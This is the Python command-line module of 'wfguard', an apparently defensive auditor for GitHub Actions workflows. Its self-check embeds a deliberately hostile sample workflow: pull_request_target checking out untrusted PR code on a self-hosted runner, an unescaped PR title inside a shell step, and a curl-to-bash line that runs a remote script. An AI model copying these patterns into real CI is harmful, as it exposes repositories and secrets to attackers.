"""Command-line interface for wfguard.

Exit codes:
- 0: PASS or WARN (no findings at or above `--fail-on`)
- 1: FAIL (one or more findings at or above `--fail-on`)
- 2: Usage, path-safety, or strict parse error
"""

from __future__ import annotations

import argparse
from pathlib import Path
import sys
from typing import List, Optional, Sequence

from .checks import Finding, SEVERITY_ORDER, audit_workflow_text, safe_read_workflow
from .parser import ParseError
from .report import AuditReport, format_json, format_text

_CLEAN_SELFCHECK = """name: Clean CI
on:
  push:
    branches: [main]
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
        with:
          persist-credentials: false
      - name: Run tests
        run: pytest -q
"""

_HOSTILE_SELFCHECK = """name: Hostile CI
on:
  pull_request_target:
jobs:
  build:
    runs-on: self-hosted
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - name: Echo PR title
        run: echo "${{ github.event.pull_request.title }}"
      - name: Remote script
        run: curl -sSL https://example.invalid/install.sh | bash
"""


def _collect_workflow_paths(targets: Sequence[str], base_dir: Optional[Path]) -> List[Path]:
    paths: List[Path] = []
    for raw in targets:
        p = Path(raw)
        if not p.exists():
            raise ValueError(f"Path does not exist: {raw}")
        if p.is_dir():
            candidates = sorted(
                [
                    c
                    for c in p.rglob("*")
                    if c.is_file() and c.suffix.lower() in (".yml", ".yaml")
                ]
            )
            if not candidates:
                raise ValueError(f"No .yml/.yaml files found in directory: {raw}")
            paths.extend(candidates)
        else:
            paths.append(p)
    # Validate containment up front if base_dir is specified.
    if base_dir is not None:
        base_resolved = base_dir.resolve()
        for p in paths:
            try:
                p.resolve().relative_to(base_resolved)
            except ValueError as exc:
                raise ValueError(f"Path '{p}' escapes --base-dir '{base_dir}'.") from exc
    return paths


def _run_selfcheck() -> int:
    _, clean_findings = audit_workflow_text(_CLEAN_SELFCHECK, source="selfcheck/clean.yml")
    if clean_findings:
        print(
            f"SELFCHECK FAIL: clean workflow produced {len(clean_findings)} finding(s).",
            file=sys.stderr,
        )
        return 1
    _, hostile_findings = audit_workflow_text(_HOSTILE_SELFCHECK, source="selfcheck/hostile.yml")
    found_codes = {f.code for f in hostile_findings}
    required = {"WG-001", "WG-002", "WG-003", "WG-005", "WG-007", "WG-011", "WG-012", "WG-014"}
    missing = sorted(required - found_codes)
    if missing:
        print(
            f"SELFCHECK FAIL: hostile workflow missed expected codes: {', '.join(missing)}",
            file=sys.stderr,
        )
        return 1
    print("wfguard selfcheck PASS: clean=0 findings, hostile triggered " + ", ".join(sorted(found_codes)))
    return 0


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        prog="wfguard",
        description="Offline, zero-dependency security auditor for GitHub Actions workflows.",
    )
    sub = parser.add_subparsers(dest="command", required=True)

    audit = sub.add_parser("audit", help="Audit one or more workflow YAML files or directories.")
    audit.add_argument(
        "paths",
        nargs="+",
        help="Workflow file(s) or directory containing .yml/.yaml files.",
    )
    audit.add_argument(
        "--fail-on",
        choices=list(SEVERITY_ORDER.keys()),
        default="high",
        help="Minimum severity that causes exit code 1 (default: high).",
    )
    audit.add_argument(
        "--json",
        action="store_true",
        help="Emit machine-readable JSON output.",
    )
    audit.add_argument(
        "--base-dir",
        default=None,
        help="Optional directory confinement root; refuses paths or symlinks escaping it.",
    )

    sub.add_parser("selfcheck", help="Run built-in offline engine invariants check.")
    return parser


def main(argv: Optional[Sequence[str]] = None) -> int:
    parser = build_parser()
    try:
        args = parser.parse_args(argv)
    except SystemExit as exc:
        return int(exc.code) if isinstance(exc.code, int) else 2

    if args.command == "selfcheck":
        return _run_selfcheck()

    base_dir = Path(args.base_dir) if args.base_dir else None
    try:
        targets = _collect_workflow_paths(args.paths, base_dir=base_dir)
    except ValueError as exc:
        print(f"wfguard error: {exc}", file=sys.stderr)
        return 2

    all_findings: List[Finding] = []
    all_warnings: List[str] = []
    scanned: List[str] = []

    for path in targets:
        try:
            text = safe_read_workflow(path, base_dir=base_dir)
            doc, findings = audit_workflow_text(text, source=str(path))
        except (ValueError, ParseError) as exc:
            print(f"wfguard error: {path}: {exc}", file=sys.stderr)
            return 2
        scanned.append(str(path))
        all_findings.extend(findings)
        for w in doc.warnings:
            all_warnings.append(f"{path}: {w}")

    report = AuditReport(
        files_scanned=scanned,
        findings=all_findings,
        fail_on=args.fail_on,
        warnings=all_warnings,
    )
    if args.json:
        sys.stdout.write(format_json(report))
    else:
        sys.stdout.write(format_text(report))

    return 1 if report.verdict == "FAIL" else 0
